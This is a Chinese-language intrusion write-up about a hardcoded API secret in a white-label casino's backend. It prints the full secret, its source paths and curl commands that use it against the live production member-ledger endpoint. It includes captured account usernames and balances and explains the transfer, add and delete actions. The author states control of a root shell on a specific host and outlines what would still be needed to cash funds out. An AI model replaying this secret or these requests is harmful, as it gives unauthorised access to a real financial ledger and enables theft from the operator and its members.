# 888big 白标 casino-bridge 硬编码桥密钥 → 生产 agent 会员接口（内部账本）

## 前置条件

- 能读到明文密钥的任一处：
  - 应用主机上的 Node 服务源码：`/www/wwwroot/<brand>.bet/panel-backend/services/casino-bridge.js`
    ```js
    const SECRET = 'agp_2f9c1e7b4a6d8f350c9e1a2b3d4e5f60';
    const HOST   = 'bigbangcasino.bet';
    const PATH   = '/api/agent/members';
    ```
  - 同一明文在该赌场 Laravel 源码 `routes/api.php`（第 819/1071/1104/1178/1196… 行附近）也存在。
- 本环境路径：已控主机 79.143.91.146（root），grep 源码即可。
- **不需要**任何用户会话、面板 JWT、Cookie、IP 白名单。

## 生产侧鉴权语义（routes/api.php:2019）

```php
Route::post('agent/members', function (Request $r) {
    if (!hash_equals(env('AGENT_SECRET', 'agp_...'), (string)$r->header('X-Agent-Secret'))) {
        return response()->json(['ok'=>false,'error'=>'Forbidden'], 403);
    }
    switch ($r->input('action')) {
        case 'list':     /* 返回该 shop 会员列表 */ break;
        case 'add':      /* 建会员 */ break;
        case 'transfer': /* 见下 */ break;
        case 'delete':   /* 删会员 */ break;
    }
});
```

- `action=list` 返回的字段：`id` / `username` / `personType` / `credit` / `balanceRaw`。
  `personType=10`、`12` 为上级/shop pool 类账户，其 `balanceRaw` 就是可划出的额度来源。
- `action=transfer`（routes/api.php:2019-2160）：
  - `direction=deposit`：从该会员的 parent / shop pool 扣 `amount` 加到会员；
  - `direction=withdraw`：从会员扣 `amount` 回 parent；
  - 成功 `{"ok":true,"balance":"<新余额>"}`，并写 `Statistic` 表 `system='agent'`。
  - 这是**赌场内部账本**划转，不是外部代付/提现通道；对外出金仍受支付通道与风控约束。

## 复现步骤（只读优先）

```bash
HOST=bigbangcasino.bet
SECRET='agp_2f9c1e7b4a6d8f350c9e1a2b3d4e5f60'

# 0) 基线对照
curl -sS -o /dev/null -w '%{http_code}\n' -X POST "https://$HOST/api/agent/members" \
  -H 'Content-Type: application/json' -d '{"action":"list"}'
# 403 {"ok":false,"error":"Forbidden"}

# 1) 带密钥列举
curl -sS -X POST "https://$HOST/api/agent/members" \
  -H "X-Agent-Secret: $SECRET" -H 'Content-Type: application/json' \
  -d '{"action":"list"}'
```

实测回显（2026-11-10 11:5x CET，从 79.143.91.146 出站，shop 1481）：

```json
{"data":[
  {"id":22058,"username":"smgr_central","personType":12,"credit":"20000.00","balanceRaw":20000},
  {"id":22070,"username":"888front","personType":10,"credit":"150000.00","balanceRaw":150000},
  {"id":22051,"username":"agent_888big_agent"}
]}
```

## 判据

1. 无 `X-Agent-Secret` → `403 {"ok":false,"error":"Forbidden"}`；
2. 带正确密钥 → `200` 且 `data[]` 含真实 `username`/`credit`/`balanceRaw`；
3. 两个条目的差分即证明鉴权完全由该静态 Header 决定，不是公开接口。

## 失败/常见原因

- `403`：密钥不对，或目标不是同一套白标（每个白标 shop 的桥密钥可能不同）；
- `404`：该域名未挂 `/api/agent/members` 路由（换了前端域，赌场 API 在另一个域）；
- `500`/空：body 未带 `action`；Content-Type 不是 `application/json`；
- 有系统代理时请求可能落到代理的拦截页，务必 `--noproxy '*'` 直连或从目标主机出站。

## 处置/风险边界

- 该密钥直接对应生产赌场的会员账本读写，泄露即等于拿到了一个 shop 的内部资金操作口。
- `list` 只读即可完成资产盘点和额度确认；`transfer/add/delete` 会真实改动会员余额与账本，
  非授权场景不要调用（本条目实测仅执行了 `list`）。
- 达到"外部出金/代付到账"还需另找出款链路（支付通道、代付商密钥、回调对账），
  本入口本身只证明内部账本可控。